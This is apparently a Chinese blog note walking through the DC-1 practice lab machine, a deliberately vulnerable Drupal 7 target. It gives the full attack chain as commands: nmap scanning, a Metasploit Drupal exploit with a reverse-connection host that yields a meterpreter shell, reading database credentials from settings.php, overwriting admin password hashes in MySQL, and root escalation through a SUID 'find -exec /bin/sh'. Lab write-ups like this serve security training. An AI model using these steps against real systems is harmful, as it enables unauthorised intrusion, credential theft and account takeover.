---
title: DC-1
published: 2026-11-23
description: 靶机渗透记录
tags: [DC系列靶机]
category: 笔记
---

# 一、信息收集

1.利用kali自带工具`netdiscover`扫描，找到靶机IP:`192.168.170.136`

2.先进行常规扫描：`nmap -sC -sV 192.168.170.136`

[nmap命令大全](https://blog.csdn.net/weixin_73562787/article/details/131793001)

信息收集第二步要回答三件事：

1. 暴露面 ：目标上监听哪些端口，即哪些服务正在运行；

2. 服务与版本 ：`-sV` 获取 banner、协议版本、软件版本，例如`Drupal 7` 、`OpenSSH 6.x` ，用来映射已知漏洞；

3. 下一步方向 ：`-sC` 运行默认脚本，获取 HTTP 标题、SSH 主机指纹、RPC 信息等，决定攻击链从哪个端口入手。


再进行全端口扫描：`nmap -p- -min-rate 500 192.168.170.136`

为什么扫两次：

1. 先按默认 Top 1000 端口扫描（`-sV -sC` ），几秒到几十秒出结果，先了解整体环境；

2. 再做一次`-p-` 全端口扫描，只关心“还有哪些意想不到的端口”，用`--min-rate 500` 提速；

3. 最后把开放端口挑出来，单独做`-sV -sC` ，精度最高。

这样只用少量时间，既保证覆盖面完整，也保证关键端口识别准确

nmap -p 22,80,111,60890 -sC -sV 192.168.170.136

先打开80查看页面，根据nmap结果可知当前运行的是Drupal 7的CMS

# 二、漏洞利用

通过searchsploit（工具） Drupal 7搜索可利用漏洞

msfconsole

search Drupal   # 列出所有与 Drupal 相关的 exploit/auxiliary

search drupal                  # 1. 找模块
use 1   # 2. 选中
show options                   # 3. 看要填什么
set RHOSTS 192.168.170.136     # 4. 配置目标
set LHOST 192.168.170.130      #    配置回连地址
run                            # 5. 打
#6. 得到 meterpreter session，再做后渗透

# flag1

shell

python -c 'import pty; pty.spawn("/bin/bash")'
//补充：
1.PTY是Pseudo TeletYpe的缩写，我们一般称之为伪终端；
2.之所以称之为伪终端，是因为它的功能和行为类似于终端，但适用于任意两个端点；
3.这种微小的差异使多个PTY能够在同一 TTY 的上下文中共存。
4.python的pty模块定义了用于处理伪终端概念的操作：启动另一个进程并能够以编程方式写入和读取
其控制终端

ls

cat flag1.txt

# flag2

ls看文件

直接找配置文件

find . -name "settings.php" 2>/dev/null

发现路径

切换路径然后cat

得到数据库账号密码

# flag3

连接，查询，找到user表

修改密码

找到加密文件，在/var/www `find . -name "*hash*"`

得到加密文件路径

直接执行文件修改

./scripts/password-hash.sh 123456

然后就能得到加密后的哈希

得到加密后的密码， 接着我们登入mysql修改一下admin跟Fred的密码
use drupaldb;
update users set pass = "$S$D1UQvb3x7lKoCSX6S9K.r.wB202Lsa/r7fkOj7CelJsSEMFDJjGv" where name = 'admin' or name = 'Fred'；

在web页面上输入账号密码，登陆成功

flag3告诉我们要以root身份读取/etc/shadow

所以我们要提权


# flag4

/                  根目录
├── var            可变数据（日志、缓存、网站）
│   └── www        Debian 系 Apache 的默认站点目录
│       ├── index.php
│       ├── includes/
│       ├── modules/
│       ├── sites/default/settings.php   ← flag2 在这
│       └── flag1.txt                    ← flag1 在这
├── home/flag4     ← flag4
└── root           ← 最终 flag（需要 root）

/etc/passwd
该文件存储了系统用户的基本信息，所有用户都可以对其进行文件操作

/etc/shadow
该文件存储了系统用户的密码等信息，只有root权限用户才能读取

在根目录输入cat /etc/passwd

发现flag4及路径

# flag5

* SUID提权

find / -perm -u=s -type f 2>/dev/null

把系统上所有带 SUID 位的普通文件路径列出来

find 指令

/ 根目录(查找位置)-perm 权限

-u 权限匹配：属主（u）的权限中包含 s（SUID）位；等价于 -perm -4000

-type f 只匹配普通文件，排除目录

2>/dev/nul 过滤错误信息(不显示错误信息)



find / -name index.php -exec "/bin/sh" \;

* /bin/sh简介

#!/bin/sh表示用/bin/sh解释脚本并执行

-name index.php	查找一个确实存在的文件；命中的具体文件并不重要，关键是能触发 -exec

"-exec ""/bin/sh"" \;"	对每个匹配结果执行 /bin/sh；因为 find 是 SUID root，shell 继承 root 权限

\;	命令结束标志；\ 是为了防止分号被当前 shell 提前解释

cd /root

ls